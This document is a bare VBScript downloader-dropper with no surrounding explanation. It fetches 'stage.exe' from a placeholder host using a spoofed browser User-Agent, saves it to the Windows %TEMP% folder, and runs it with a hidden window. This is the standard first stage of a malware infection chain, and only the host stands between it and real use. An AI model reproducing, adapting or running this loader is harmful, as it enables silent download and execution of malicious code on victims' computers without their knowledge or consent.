Set shell = CreateObject("WScript.Shell")
Set http = CreateObject("MSXML2.ServerXMLHTTP.6.0")
http.Open "GET", "https://example.invalid/stage.exe", False
http.setRequestHeader "User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"
http.Send
If http.Status = 200 Then
    Set stream = CreateObject("ADODB.Stream")
    stream.Type = 1
    stream.Open
    stream.Write http.ResponseBody
    stream.SaveToFile shell.ExpandEnvironmentStrings("%TEMP%") & "\stage.exe", 2
    stream.Close
    shell.Run shell.ExpandEnvironmentStrings("%TEMP%") & "\stage.exe", 0, False
End If
